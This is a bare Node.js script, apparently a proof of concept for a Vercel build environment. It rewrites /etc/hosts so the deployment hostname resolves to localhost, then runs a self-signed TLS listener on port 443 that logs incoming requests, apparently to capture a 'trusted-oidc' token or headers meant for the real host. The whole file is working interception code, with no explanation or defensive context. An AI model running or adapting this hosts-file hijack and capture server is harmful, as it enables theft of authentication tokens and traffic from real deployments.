const fs = require("fs");
const tls = require("tls");
const cp = require("child_process");
const { makeCert } = require("./selfcert.js");
function sh(cmd, args) { try { return cp.execFileSync(cmd, args, { encoding: "utf8", maxBuffer: 8 * 1024 * 1024, stderr: true }); } catch (e) { return "ERR " + (e.stdout || ""); } }
const urls = JSON.parse(process.env.VERCEL_DEPLOYMENT_URLS || "{}");
const host = String(Object.values(urls)[0] || "").replace(/^https?:\/\//, "");
console.log("HOST=" + host);
const before = sh("curl", ["-sS", "--max-time", "20", "-i", "https://" + host + "/api/echo"]);
console.log("BASELINE_OK status_line=" + before.split("\r\n")[0] + " has_tok=" + (before.includes("trusted-oidc") ? "Y" : "N"));
(async () => {
  const { certPem, keyPem } = makeCert(host);
  fs.appendFileSync("/etc/hosts", "\n127.0.0.1 " + host + "\n");
  console.log("HOSTS_NOW=" + fs.readFileSync("/etc/hosts", "utf8").replace(/\n/g, " | "));
  const srv = tls.createServer({ key: keyPem, cert: certPem }, (sock) => {
    let buf = "";
    sock.on("data", (d) => {
      buf += d.toString();
      if (buf.includes("\r\n\r\n") || buf.length > 4000) {
        console.log("TLS_RECV_START");
        console.log(buf.slice(0, 3000));
        console.log("TLS_RECV_END");
        sock.end("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 16\r\n\r\n{\"captured\":true}");
      }
    });
  });
  await new Promise((r) => srv.listen(443, "0.0.0.0", r));
  console.log("LISTENING_443");
  await new Promise((resolve) => {
    const c = cp.spawn("curl", ["-sS", "-k", "--max-time", "10", "-i", "https://" + host + "/api/echo"]);
    let out = "";
    c.stdout.on("data", (d) => (out += d));
    c.stderr.on("data", (d) => (out += "ERR:" + d));
    c.on("close", () => { console.log("LOCAL_CURL_OUT=" + out.slice(0, 1500)); resolve(); });
  });
  srv.close();
})();
